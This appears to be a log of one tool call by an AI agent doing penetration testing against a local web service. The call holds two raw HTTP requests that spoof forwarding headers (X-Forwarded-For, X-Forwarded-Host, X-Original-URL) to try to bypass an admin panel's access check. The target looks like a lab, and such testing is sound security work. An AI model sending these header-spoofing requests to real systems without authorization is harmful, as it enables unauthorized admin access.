# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"admin_panel_xfh_admin","params":{"max-body-size":3000,"packet":"GET /admin_panel HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nCookie: session=Yd4lbemEGKIMmhbpVQ-4p-PHD-ujtLa5ui1DDc_WmBw\r\nX-Forwarded-Host: internal.router\r\nX-Forwarded-For: 127.0.0.1\r\nX-Real-IP: 127.0.0.1\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"reason":"在 admin_panel 上叠加伪造转发头(internal.router + 本地IP), 测后端是否据头部误判管理员","tool_name":"do_http_request"},{"identifier":"admin_panel_xff_spoof","params":{"max-body-size":3000,"packet":"GET /admin_panel HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nCookie: session=Yd4lbemEGKIMmhbpVQ-4p-PHD-ujtLa5ui1DDc_WmBw\r\nX-Forwarded-For: 172.18.0.5\r\nX-Forwarded-Host: haproxy\r\nX-Original-URL: /admin_panel\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"reason":"用 haproxy 内部IP与 X-Original-URL 变体测后端信任边界","tool_name":"do_http_request"}],"identifier":"admin_header_bypass_probe"}
```

